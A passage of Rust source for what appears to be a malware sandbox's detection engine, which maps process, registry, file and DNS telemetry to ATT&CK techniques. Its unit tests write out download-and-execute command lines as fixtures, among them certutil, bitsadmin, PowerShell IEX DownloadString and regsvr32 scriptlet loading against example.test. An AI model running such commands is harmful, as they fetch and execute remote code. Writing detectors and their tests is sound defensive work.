        .map(|index| &command[index + "-command ".len()..])
        .or_else(|| {
            command
                .find("-c ")
                .map(|index| &command[index + "-c ".len()..])
        })
        .unwrap_or(command)
        .trim_start()
        .trim_start_matches(['"', '\'']);

    script
        .split([';', '|', '\n', '{', '(', '&'])
        .any(|segment| {
            let segment = segment.trim_start();
            segment == alias
                || segment
                    .strip_prefix(alias)
                    .is_some_and(|rest| rest.starts_with(char::is_whitespace))
        })
}

/// `reg save` writes a hive; the subcommand must come before the hive, so
/// `reg query HKLM\SAM /v Save` is not a dump.
fn reg_save_hive(command: &str) -> bool {
    let Some(save) = command.find(" save ") else {
        return false;
    };
    [
        "hklm\\sam",
        "hklm\\security",
        "hklm\\system",
        "\\config\\sam",
        "\\config\\security",
        "\\config\\system",
    ]
    .iter()
    .any(|hive| command.find(hive).is_some_and(|hive| save < hive))
}

fn network_behavior(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    connections: &[SandboxConnection],
    etw_events: &[SandboxEtwEvent],
    scope: &HashSet<u32>,
    dns_telemetry: bool,
) {
    if !dns_telemetry {
        return;
    }
    // DNS events come from the resolver, not from the sample PID; keep them
    // and tie the direct-IP rule to the connection's process scope instead.
    dga_queries(findings, seen, etw_events);
    dns_tunneling(findings, seen, etw_events);
    direct_ip_connections(findings, seen, connections, etw_events, scope);
}

/// A worm or scanner touches several hosts on the SMB/RPC ports. One host is
/// normal file-share or RPC traffic; the rule needs three distinct ones. The
/// evidence is the connection snapshot: a connection that never left SYN_SENT
/// is a blocked attempt, not an observed service.
fn service_scanning(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    connections: &[SandboxConnection],
    scope: &HashSet<u32>,
) {
    const PORTS: [u16; 3] = [135, 139, 445];
    const HOSTS: usize = 3;
    let mut hosts: HashSet<String> = HashSet::new();
    let mut examples: Vec<String> = Vec::new();
    for connection in connections {
        if !scope.contains(&connection.pid) {
            continue;
        }
        if connection.state.eq_ignore_ascii_case("synsent") {
            continue;
        }
        let Some(port) = remote_port(&connection.remote) else {
            continue;
        };
        if !PORTS.contains(&port) {
            continue;
        }
        let Some(ip) = remote_ip(&connection.remote) else {
            continue;
        };
        if is_loopback(&ip) {
            continue;
        }
        if hosts.insert(ip) && examples.len() < HOSTS {
            examples.push(connection.remote.clone());
        }
    }
    if hosts.len() >= HOSTS {
        examples.sort();
        push(
            findings,
            seen,
            "T1046",
            "SMB/RPC service discovery",
            format!(
                "{} distinct hosts on 135/139/445, e.g. {}",
                hosts.len(),
                examples.join(", ")
            ),
        );
    }
}

fn remote_port(remote: &str) -> Option<u16> {
    let (_, port) = remote.rsplit_once(':')?;
    port.trim_matches(']').parse().ok()
}

fn is_loopback(ip: &str) -> bool {
    let ip = ip.to_ascii_lowercase();
    ip == "::1" || ip.starts_with("127.") || ip.starts_with("::ffff:127.")
}

/// DNS tunneling pushes encoded data in long labels under one parent domain.
/// Three distinct long-label queries to the same parent are enough for a
/// signal; the report still says "compatible", not a verdict. Repetitions of
/// one name (a resolver retry) do not count.
fn dns_tunneling(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    etw_events: &[SandboxEtwEvent],
) {
    const MIN_LABEL: usize = 40;
    const MIN_QUERIES: usize = 3;
    let mut by_parent: HashMap<String, (HashSet<String>, String)> = HashMap::new();
    for event in etw_events {
        if event.kind != "dns-query" {
            continue;
        }
        let name = event
            .detail
            .split_whitespace()
            .next()
            .unwrap_or("")
            .trim_end_matches('.')
            .to_ascii_lowercase();
        let labels: Vec<&str> = name.split('.').collect();
        if labels.len() < 3 {
            continue;
        }
        if labels.iter().map(|label| label.len()).max().unwrap_or(0) < MIN_LABEL {
            continue;
        }
        let parent = labels[labels.len() - 2..].join(".");
        let entry = by_parent
            .entry(parent)
            .or_insert((HashSet::new(), name.clone()));
        entry.0.insert(name.clone());
        if name.len() > entry.1.len() {
            entry.1 = name;
        }
    }
    let mut parents: Vec<(String, usize, String)> = by_parent
        .into_iter()
        .map(|(parent, (names, example))| (parent, names.len(), example))
        .collect();
    parents.sort_by(|left, right| left.0.cmp(&right.0));
    for (parent, count, example) in parents {
        if count >= MIN_QUERIES {
            push(
                findings,
                seen,
                "T1071.004",
                "DNS tunneling signal",
                format!(
                    "{count} distinct long queries to {parent}, e.g. {}",
                    snippet(&example, 80)
                ),
            );
        }
    }
}

fn dga_queries(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    etw_events: &[SandboxEtwEvent],
) {
    const THRESHOLD: usize = 10;
    const WINDOW_MS: i64 = 10_000;
    let mut nxdomain: Vec<(i64, String)> = Vec::new();
    for event in etw_events {
        if event.kind != "dns-query" {
            continue;
        }
        let Some((name, status)) = event.detail.rsplit_once(" (status ") else {
            continue;
        };
        let status = status.trim_end_matches(')').trim();
        if status != "9003" && status != "3" {
            continue;
        }
        let name = name.trim().trim_end_matches('.').to_ascii_lowercase();
        if name.is_empty() {
            continue;
        }
        nxdomain.push((event.at_ms, name));
    }
    if nxdomain.len() < THRESHOLD {
        return;
    }
    nxdomain.sort_by_key(|(at, _)| *at);
    for (index, (start, _)) in nxdomain.iter().enumerate() {
        let mut unique: HashSet<&str> = HashSet::new();
        for (at, name) in &nxdomain[index..] {
            if *at - *start > WINDOW_MS {
                break;
            }
            unique.insert(name.as_str());
            if unique.len() >= THRESHOLD {
                let mut examples: Vec<&str> = unique.iter().copied().take(3).collect();
                examples.sort_unstable();
                push(
                    findings,
                    seen,
                    "T1568.002",
                    "DGA-like NXDOMAIN burst",
                    format!(
                        "{} unique NXDOMAIN name(s) within {} s, e.g. {}",
                        unique.len(),
                        WINDOW_MS / 1000,
                        examples.join(", ")
                    ),
                );
                return;
            }
        }
    }
}

fn direct_ip_connections(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    connections: &[SandboxConnection],
    etw_events: &[SandboxEtwEvent],
    scope: &HashSet<u32>,
) {
    let mut resolved: HashSet<String> = HashSet::new();
    for event in etw_events {
        if event.kind != "dns-query" {
            continue;
        }
        let Some((_, answers)) = event.detail.split_once(" -> ") else {
            continue;
        };
        for token in answers.split(|character: char| {
            character == ',' || character == ';' || character.is_whitespace()
        }) {
            let token =
                token.trim_matches(|character: char| matches!(character, '[' | ']' | '(' | ')'));
            if !token.is_empty() {
                resolved.insert(token.to_ascii_lowercase());
            }
        }
    }
    let mut seen_ips: HashSet<String> = HashSet::new();
    for connection in connections {
        if !scope.contains(&connection.pid) {
            continue;
        }
        let Some(ip) = remote_ip(&connection.remote) else {
            continue;
        };
        if !is_public_ip(&ip) {
            continue;
        }
        let key = ip.to_ascii_lowercase();
        if resolved.contains(&key) || !seen_ips.insert(key) {
            continue;
        }
        push(
            findings,
            seen,
            "T1071",
            "Direct-IP connection without observed DNS",
            format!("{ip} (pid {})", connection.pid),
        );
    }
}

fn remote_ip(remote: &str) -> Option<String> {
    let (address, _port) = remote.rsplit_once(':')?;
    let address = address.trim_matches(|character: char| matches!(character, '[' | ']'));
    if address.is_empty() {
        return None;
    }
    Some(address.to_string())
}

fn is_public_ip(ip: &str) -> bool {
    if ip.contains(':') {
        let lower = ip.to_ascii_lowercase();
        return !(lower == "::"
            || lower == "::1"
            || lower.starts_with("fe80:")
            || lower.starts_with("fc")
            || lower.starts_with("fd")
            || lower.starts_with("ff")
            || lower.starts_with("2001:db8:")
            || lower.starts_with("::ffff:"));
    }
    let octets: Vec<u8> = ip.split('.').filter_map(|part| part.parse().ok()).collect();
    if octets.len() != 4 {
        return false;
    }
    let first = octets[0];
    let second = octets[1];
    !(first == 0
        || first == 10
        || first == 127
        || (first == 169 && second == 254)
        || (first == 172 && (16..=31).contains(&second))
        || (first == 192 && second == 168)
        || first >= 224)
}

fn dropped_executables(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    etw_events: &[SandboxEtwEvent],
    scope: &HashSet<u32>,
) {
    for event in etw_events {
        if !event_in_scope(event, scope) || event.kind != "file-create" {
            continue;
        }
        // Stuxnet-class droppers write their DLLs as `*.tmp` inside the
        // Windows directories. A `.tmp` elsewhere is ordinary temp traffic.
        let is_drop = has_executable_extension(&event.detail)
            || (has_extension(&event.detail, "tmp") && is_system_path(&event.detail));
        if !is_drop {
            continue;
        }
        if is_powershell_policy_test(&event.detail) || is_cache_path(&event.detail) {
            continue;
        }
        let pid = event
            .pid
            .map(|pid| format!(" (pid {pid})"))
            .unwrap_or_default();
        push(
            findings,
            seen,
            "T1105",
            "Dropped executable or script",
            format!("{}{pid}", event.detail),
        );
    }
}

/// Paths under the known guest caches, which the report already marks as cache,
/// are not attributed as dropped files or data destruction.
fn is_cache_path(path: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    [
        r"\appdata\local\packages\",
        r"\appdata\local\microsoft\windows\",
        r"\appdata\local\microsoft\edge\",
        r"\windows\system32\catroot2\",
    ]
    .iter()
    .any(|fragment| lower.contains(fragment))
}

/// PowerShell writes a temporary script to check the execution policy before it
/// runs anything; it is interpreter noise, not a dropped script.
fn is_powershell_policy_test(path: &str) -> bool {
    std::path::Path::new(path)
        .file_name()
        .and_then(|name| name.to_str())
        .is_some_and(|name| name.starts_with("__PSScriptPolicyTest_"))
}

/// Ransomware leaves encrypted files with a family extension or a ransom note
/// in the file snapshot. Three extension hits or one note are enough to label
/// it as an observed technique; a single `.locked` file is not.
fn ransomware(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    file_events: &[SandboxFileEvent],
) {
    const EXTENSIONS: &[&str] = &[
        "wncry",
        "wcry",
        "encrypted",
        "locked",
        "crypt",
        "enc",
        "zepto",
        "cerber",
        "locky",
        "vault",
        "dharma",
        "phobos",
        "mallox",
        "conti",
        "revil",
        "sodinokibi",
        "hive",
        "blackcat",
        "royal",
        "akira",
        "clop",
        "babuk",
        "ryk",
        "eight",
    ];
    const NOTES: &[&str] = &[
        "@please_read_me@",
        "@wanadecryptor@",
        "how_to_decrypt",
        "decrypt_instructions",
        "recover_files",
        "readme_for_decrypt",
        "restore_files",
        "help_decrypt",
    ];

    let mut extensions = 0usize;
    let mut example: Option<String> = None;
    let mut note: Option<String> = None;
    for file in file_events {
        if file.cache {
            continue;
        }
        let path = std::path::Path::new(&file.path);
        let name = path
            .file_name()
            .and_then(|name| name.to_str())
            .unwrap_or("")
            .to_ascii_lowercase();
        if NOTES.iter().any(|needle| name.contains(needle)) {
            note = Some(file.path.clone());
            break;
        }
        let Some(extension) = path.extension().and_then(|extension| extension.to_str()) else {
            continue;
        };
        if EXTENSIONS
            .iter()
            .any(|known| extension.eq_ignore_ascii_case(known))
        {
            extensions += 1;
            if example.is_none() {
                example = Some(file.path.clone());
            }
        }
    }

    if let Some(note) = note {
        push(
            findings,
            seen,
            "T1486",
            "Data encrypted for impact",
            format!("ransom note {note} (snapshot)"),
        );
    } else if extensions >= 3 {
        let example = example.unwrap_or_default();
        push(
            findings,
            seen,
            "T1486",
            "Data encrypted for impact",
            format!("{extensions} file(s) with a ransomware extension, e.g. {example} (snapshot)"),
        );
    }
}

fn push(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    technique: &str,
    title: &str,
    detail: String,
) {
    push_with_key(findings, seen, technique, title, detail.clone(), detail);
}

fn push_with_key(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    technique: &str,
    title: &str,
    detail: String,
    key_detail: String,
) {
    if findings.len() >= MAX_FINDINGS {
        return;
    }
    let key = format!("{technique}\u{1f}{key_detail}");
    if !seen.insert(key) {
        return;
    }
    let technique_count = findings
        .iter()
        .filter(|finding| finding.technique == technique)
        .count();
    if technique_count >= MAX_PER_TECHNIQUE {
        return;
    }
    findings.push(BehaviorFinding {
        technique: technique.to_string(),
        title: title.to_string(),
        detail,
    });
}

/// Registry paths are case-insensitive, and IFEO is reflected into the
/// `WOW6432Node` view, so both views of the same key share a dedupe key. The
/// evidence text keeps the original path.
fn persistence_key(technique: &str, detail: &str) -> String {
    let lower = source_key(detail);
    if technique == "T1546.012" {
        lower.replace("\\wow6432node\\", "\\")
    } else {
        lower
    }
}

/// The trace and the hive snapshot can both see the same registry write; the
/// pid and source suffixes are evidence, not identity, so one write is one
/// finding.
fn source_key(detail: &str) -> String {
    let mut key = detail.trim_end_matches(" (snapshot)").to_string();
    if let Some(index) = key.find(" (pid ") {
        key.truncate(index);
    }
    key.trim_end_matches('\\').to_ascii_lowercase()
}

fn is_run_key(path: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    [
        "\\currentversion\\run",
        "\\currentversion\\runonce",
        "\\currentversion\\policies\\explorer\\run",
    ]
    .iter()
    .any(|key| lower.ends_with(key) || lower.contains(&format!("{key}\\")))
}

fn is_office(name: &str) -> bool {
    matches!(
        name,
        "winword.exe"
            | "excel.exe"
            | "powerpnt.exe"
            | "outlook.exe"
            | "onenote.exe"
            | "msaccess.exe"
            | "mspub.exe"
            | "visio.exe"
    )
}

fn is_shell(name: &str) -> bool {
    matches!(
        name,
        "cmd.exe"
            | "powershell.exe"
            | "pwsh.exe"
            | "wscript.exe"
            | "cscript.exe"
            | "mshta.exe"
            | "rundll32.exe"
            | "regsvr32.exe"
            | "certutil.exe"
            | "bitsadmin.exe"
    )
}

fn dropped_drivers(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    etw_events: &[SandboxEtwEvent],
    scope: &HashSet<u32>,
) {
    for event in etw_events {
        if !event_in_scope(event, scope)
            || event.kind != "file-create"
            || !has_driver_extension(&event.detail)
        {
            continue;
        }
        let pid = event
            .pid
            .map(|pid| format!(" (pid {pid})"))
            .unwrap_or_default();
        push(
            findings,
            seen,
            "T1014",
            "Kernel driver dropped",
            format!("{}{pid}", event.detail),
        );
    }
}

fn has_extension(path: &str, expected: &str) -> bool {
    std::path::Path::new(path)
        .extension()
        .and_then(|extension| extension.to_str())
        .is_some_and(|extension| extension.eq_ignore_ascii_case(expected))
}

/// A named stream is hidden data on a file; Zone.Identifier is the normal
/// Mark of the Web and stays out. A reparse point created by the sample hides
/// or redirects a path without storing the bytes there.
fn file_metadata(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    streams: &[String],
    reparse: &[String],
) {
    for item in streams {
        // path|name|size, but a stream name may itself contain '|'. The path
        // cannot, and the size is the last segment.
        let Some(first) = item.find('|') else {
            continue;
        };
        let Some(last) = item.rfind('|') else {
            continue;
        };
        if last <= first {
            continue;
        }
        let name = &item[first + 1..last];
        if name.is_empty() || name.eq_ignore_ascii_case("Zone.Identifier") {
            continue;
        }
        push(
            findings,
            seen,
            "T1564.004",
            "Alternate data stream",
            item.clone(),
        );
    }
    for item in reparse {
        push(findings, seen, "T1564.004", "Reparse point", item.clone());
    }
}

/// A driver loaded from a user-writable folder is kernel code the sample put
/// there; Windows' own drivers live under System32. A blocked load is the same
/// attempt stopped by signature policy. The key keeps this separate from the
/// drop rule for the same path.
fn driver_loads(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    etw_events: &[SandboxEtwEvent],
    scope: &HashSet<u32>,
) {
    for event in etw_events {
        if !event_in_scope(event, scope) || !has_extension(&event.detail, "sys") {
            continue;
        }
        let (title, key) = match event.kind.as_str() {
            "driver-load" if is_user_writable_path(&event.detail) => (
                "Kernel driver loaded from a user folder",
                format!("load:{}", event.detail),
            ),
            "driver-load-failed" if is_user_writable_path(&event.detail) => (
                "Kernel driver load attempted from a user folder",
                format!("failed:{}", event.detail),
            ),
            "driver-policy" if is_user_writable_path(&event.detail) => (
                "Kernel driver failed signature policy",
                format!("policy:{}", event.detail),
            ),
            _ => continue,
        };
        push_with_key(findings, seen, "T1014", title, event.detail.clone(), key);
    }
}

/// A shared module loaded from a user-writable folder means the process ran code
/// it placed there. Windows' own libraries never match this filter.
fn image_loads(
    findings: &mut Vec<BehaviorFinding>,
    seen: &mut HashSet<String>,
    etw_events: &[SandboxEtwEvent],
    scope: &HashSet<u32>,
) {
    for event in etw_events {
        if !event_in_scope(event, scope)
            || event.kind != "image-load"
            || !is_shared_module(&event.detail)
            || is_cache_path(&event.detail)
            || is_platform_image(&event.detail)
            || !is_user_writable_path(&event.detail)
        {
            continue;
        }
        let pid = event
            .pid
            .map(|pid| format!(" (pid {pid})"))
            .unwrap_or_default();
        let (technique, title) = if is_sideload_name(&event.detail) {
            ("T1574.002", "DLL sideloading candidate")
        } else {
            ("T1129", "Shared module from a user folder")
        };
        push(
            findings,
            seen,
            technique,
            title,
            format!("{}{pid}", event.detail),
        );
    }
}

/// DLLs that Windows and signed applications commonly load by name. A copy in a
/// user-writable folder is a sideloading candidate; a portable app can ship the
/// same DLL, so the report says candidate, not hijack.
fn is_sideload_name(path: &str) -> bool {
    const NAMES: &[&str] = &[
        "version.dll",
        "winmm.dll",
        "dbghelp.dll",
        "cryptbase.dll",
        "profapi.dll",
        "uxtheme.dll",
        "dwmapi.dll",
        "wtsapi32.dll",
        "secur32.dll",
        "netapi32.dll",
    ];
    let name = path.rsplit(['\\', '/']).next().unwrap_or("");
    NAMES
        .iter()
        .any(|candidate| name.eq_ignore_ascii_case(candidate))
}

/// A shared module is a library the process loaded, not its own executable
/// image: a sample running from a user folder is T1036/T1105 evidence, not a
/// shared module.
fn is_shared_module(path: &str) -> bool {
    has_extension(path, "dll") || has_extension(path, "ocx")
}

/// Paths a standard user can write to: the profile, ProgramData, the Windows
/// temp folder and any temp folder. Used where the path alone is the evidence.
fn is_user_writable_path(path: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    [
        r"\users\",
        r"\appdata\",
        r"\programdata\",
        r"\windows\temp\",
        r"\temp\",
    ]
    .iter()
    .any(|fragment| lower.contains(fragment))
}

/// The Defender platform lives under ProgramData and its AMSI provider loads
/// into a scanning process; that load is the harness reacting to the sample, not
/// the sample's own library.
fn is_platform_image(path: &str) -> bool {
    path.to_ascii_lowercase()
        .contains(r"\programdata\microsoft\windows defender\")
}

/// A service install writes the values that point Windows at the binary; the
/// Sandboxie driver's `SBIE_*` state values and a bare key are not evidence.
fn is_service_config_value(detail: &str) -> bool {
    const VALUES: &[&str] = &[
        "imagepath",
        "servicedll",
        "servicedllunloadonstop",
        "failurecommand",
        "start",
        "type",
        "errorcontrol",
        "objectname",
    ];
    detail.rsplit('\\').next().is_some_and(|value| {
        VALUES
            .iter()
            .any(|expected| value.eq_ignore_ascii_case(expected))
    })
}

fn is_system_path(path: &str) -> bool {
    let path = path.to_ascii_lowercase();
    path.contains("\\windows\\system32\\") || path.contains("\\windows\\syswow64\\")
}

fn has_driver_extension(path: &str) -> bool {
    matches!(
        std::path::Path::new(path)
            .extension()
            .and_then(|extension| extension.to_str())
            .unwrap_or("")
            .to_ascii_lowercase()
            .as_str(),
        "sys" | "drv"
    )
}

fn has_executable_extension(path: &str) -> bool {
    let Some(extension) = std::path::Path::new(path)
        .extension()
        .and_then(|ext| ext.to_str())
    else {
        return false;
    };
    matches!(
        extension.to_ascii_lowercase().as_str(),
        "exe"
            | "dll"
            | "scr"
            | "pif"
            | "com"
            | "bat"
            | "cmd"
            | "ps1"
            | "vbs"
            | "vbe"
            | "js"
            | "jse"
            | "wsf"
            | "hta"
            | "msi"
            | "lnk"
    )
}

fn snippet(text: &str, max: usize) -> String {
    let mut out: String = text.chars().take(max).collect();
    if text.chars().count() > max {
        out.push('…');
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn process(pid: u32, parent: u32, name: &str, command: Option<&str>) -> SandboxProcess {
        SandboxProcess {
            pid,
            parent,
            name: Some(name.to_string()),
            path: None,
            command: command.map(str::to_string),
            first_seen_ms: None,
        }
    }

    fn etw(kind: &str, pid: u32, detail: &str) -> SandboxEtwEvent {
        etw_at(kind, pid, detail, 0)
    }

    fn etw_at(kind: &str, pid: u32, detail: &str, at_ms: i64) -> SandboxEtwEvent {
        SandboxEtwEvent {
            at_ms,
            kind: kind.to_string(),
            pid: Some(pid),
            detail: detail.to_string(),
        }
    }

    fn connection(remote: &str, pid: u32) -> SandboxConnection {
        SandboxConnection {
            remote: remote.to_string(),
            pid,
            state: "Established".to_string(),
            first_seen_ms: Some(0),
        }
    }

    fn analyze_network(
        events: &[SandboxEtwEvent],
        connections: &[SandboxConnection],
        dns_telemetry: bool,
    ) -> Vec<BehaviorFinding> {
        let processes = vec![process(100, 0, "sample.exe", None)];
        analyze_with_connections(
            &processes,
            Some(100),
            events,
            &[],
            &[],
            &[],
            &[],
            &[],
            NetworkEvidence::new(connections, dns_telemetry),
        )
    }

    fn techniques(findings: &[BehaviorFinding]) -> Vec<&str> {
        findings
            .iter()
            .map(|finding| finding.technique.as_str())
            .collect()
    }

    #[test]
    fn persistence_entries_map_to_their_technique() {
        let persistence = vec![
            "service: VCDTest -> C:\\Windows\\System32\\cmd.exe".to_string(),
            "task: \\VCDTest -> cmd.exe".to_string(),
            "wmi: filter VCDTest (SELECT * FROM __InstanceCreationEvent)".to_string(),
            "not a persistence entry".to_string(),
        ];

        let findings = analyze(&[], None, &[], &[], &persistence, &[]);

        assert_eq!(
            techniques(&findings),
            vec!["T1543.003", "T1053.005", "T1546.003"]
        );
    }

    #[test]
    fn startup_folder_files_are_observed_from_both_sources() {
        let events = vec![etw(
            "file-create",
            7,
            "C:\\Users\\a\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\evil.exe",
        )];
        let files = vec![
            file("C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\evil.lnk"),
            file("C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\evil.url"),
            file("C:\\Users\\a\\Desktop\\evil.exe"),
            file(
                "C:\\Users\\a\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\notes.txt",
            ),
        ];

        let findings = analyze(&[], None, &events, &[], &[], &files);

        assert_eq!(
            techniques(&findings),
            vec!["T1547.001", "T1547.001", "T1547.001", "T1105"]
        );
        assert!(findings[0].detail.contains("pid 7"));
        assert!(findings[1].detail.contains("(snapshot)"));
        assert!(findings[2].detail.contains("evil.url"));
    }

    #[test]
    fn winlogon_ifeo_com_and_defender_keys_are_observed() {
        let events = vec![
            etw(
                "registry-set",
                5,
                "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Userinit",
            ),
            etw(
                "registry-set",
                6,
                "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\notepad.exe\\Debugger",
            ),
            etw(
                "registry-create",
                7,
                "HKCU\\Software\\Classes\\CLSID\\{ABC}\\InprocServer32",
            ),
            etw(
                "registry-set",
                7,
                "HKCU\\Software\\Classes\\CLSID\\{ABC}\\InprocServer32\\",
            ),
            etw(
                "registry-set",
                8,
                "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\DisableAntiSpyware",
            ),
        ];
        let changed = vec![
            "HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell = C:\\evil.exe"
                .to_string(),
            "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection\\DisableRealtimeMonitoring = 1"
                .to_string(),
        ];

        let findings = analyze(&[], None, &events, &changed, &[], &[]);

        assert_eq!(
            techniques(&findings),
            vec![
                "T1547.004",
                "T1546.012",
                "T1546.015",
                "T1562.001",
                "T1547.004",
                "T1562.001"
            ]
        );
        assert!(findings[0].detail.contains("pid 5"));
        assert!(findings[4].detail.contains("(snapshot)"));
    }

    #[test]
    fn benign_registry_values_are_not_persistence() {
        let events = vec![
            etw(
                "registry-set",
                1,
                "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\ShellExtension",
            ),
            etw(
                "registry-set",
                1,
                "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\notepad.exe\\GlobalFlag",
            ),
            etw(
                "registry-set",
                1,
                "HKCU\\Software\\Classes\\CLSID\\{ABC}\\LocalServer32",
            ),
            etw(
                "registry-set",
                1,
                "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\DisableAntiSpywareBackup",
            ),
            etw(
                "registry-set",
                1,
                "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\UserinitBackup",
            ),
        ];

        let findings = analyze(&[], None, &events, &[], &[], &[]);

        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn a_run_key_is_observed_and_deduplicated() {
        let events = vec![
            etw(
                "registry-set",
                42,
                "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\VCD",
            ),
            etw(
                "registry-set",
                42,
                "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\VCD",
            ),
            etw("registry-set", 42, "HKCU\\Software\\VCD\\Other"),
        ];

        let findings = analyze(&[], None, &events, &[], &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1547.001"]);
        assert!(findings[0].detail.contains("pid 42"));
    }

    #[test]
    fn a_hkcu_run_once_snapshot_is_a_run_key() {
        let changed = vec![
            "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\VCD = cmd.exe"
                .to_string(),
        ];

        let findings = analyze(&[], None, &[], &changed, &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1547.001"]);
        assert!(findings[0].detail.contains("(snapshot)"));
    }

    #[test]
    fn a_wow6432node_ifeo_debugger_is_observed() {
        let events = vec![
            etw(
                "registry-set",
                9,
                "HKLM\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\foo.exe\\Debugger",
            ),
            etw(
                "registry-set",
                9,
                "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\foo.exe\\Debugger",
            ),
        ];

        let findings = analyze(&[], None, &events, &[], &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1546.012"]);
    }

    #[test]
    fn an_office_parent_and_encoded_powershell_are_two_observations() {
        let processes = vec![
            process(10, 0, "WINWORD.EXE", None),
            process(
                11,
                10,
                "powershell.exe",
                Some("powershell -NoProfile -EncodedCommand ZQBjAGgAbwA="),
            ),
        ];

        let findings = analyze(&processes, Some(10), &[], &[], &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1204.002", "T1059.001"]);
        assert!(findings[1].detail.contains("EncodedCommand"));
    }

    #[test]
    fn proxy_execution_from_signed_binaries_is_observed() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "mshta.exe",
                Some("mshta.exe http://example.test/a.hta"),
            ),
            process(
                102,
                100,
                "regsvr32.exe",
                Some("regsvr32.exe /s /i:https://example.test/a.sct scrobj.dll"),
            ),
            process(
                103,
                100,
                "rundll32.exe",
                Some("rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \""),
            ),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert_eq!(
            techniques(&findings),
            vec!["T1218.005", "T1218.010", "T1218.011"]
        );
        assert!(findings[0].detail.contains("http://example.test/a.hta"));
        assert!(findings[0].detail.contains("pid 101"));
    }

    #[test]
    fn a_quoted_regsvr32_url_is_observed() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "regsvr32.exe",
                Some("regsvr32.exe /s /i:\"https://example.test/a.sct\" C:\\payload.dll"),
            ),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert_eq!(techniques(&findings), vec!["T1218.010"]);
    }

    #[test]
    fn the_missing_proxy_execution_binaries_are_observed() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "cmstp.exe",
                Some(r"cmstp.exe /s C:\Users\a\AppData\Local\Temp\vcd.inf"),
            ),
            process(
                102,
                100,
                "odbcconf.exe",
                Some(r"odbcconf.exe /a {regsvr C:\Users\a\AppData\Local\Temp\vcd.dll}"),
            ),
            process(
                103,
                100,
                "mmc.exe",
                Some(r"mmc.exe C:\Users\a\AppData\Local\Temp\vcd.msc"),
            ),
            process(
                104,
                100,
                "msbuild.exe",
                Some(r"msbuild.exe C:\Users\a\AppData\Local\Temp\vcd.proj"),
            ),
        ];

        let findings = analyze(&processes, Some(100), &[], &[], &[], &[]);

        assert_eq!(
            techniques(&findings),
            vec!["T1218.003", "T1218.008", "T1218.012", "T1127.001"]
        );
        assert!(findings[0].detail.contains("vcd.inf"));
    }

    #[test]
    fn proxy_execution_requires_the_attacker_content() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "cmstp.exe",
                Some(r"cmstp.exe /s C:\Windows\INF\vcd.inf"),
            ),
            process(
                102,
                100,
                "odbcconf.exe",
                Some(r"odbcconf.exe /a {CONFIGDSN SQLServer DSN=vcd}"),
            ),
            process(103, 100, "mmc.exe", Some(r"mmc.exe")),
            process(
                104,
                100,
                "msbuild.exe",
                Some(r"msbuild.exe C:\Program Files\App\App.csproj"),
            ),
        ];

        assert!(analyze(&processes, Some(100), &[], &[], &[], &[]).is_empty());
    }

    #[test]
    fn downloads_decoding_bits_and_wmi_are_observed() {
        let processes = vec![
            process(100, 0, "sample.exe", None),
            process(
                101,
                100,
                "certutil.exe",
                Some("certutil.exe /urlcache -split -f http://example.test/a.exe a.exe"),
            ),
            process(
                102,
                100,
                "bitsadmin.exe",
                Some("bitsadmin.exe -transfer job http://example.test/a.exe C:\\a.exe"),
            ),
            process(
                103,
                100,
                "powershell.exe",
                Some(
                    "powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://example.test/p.ps1')\"",
                ),
            ),
            process(
                104,
                100,
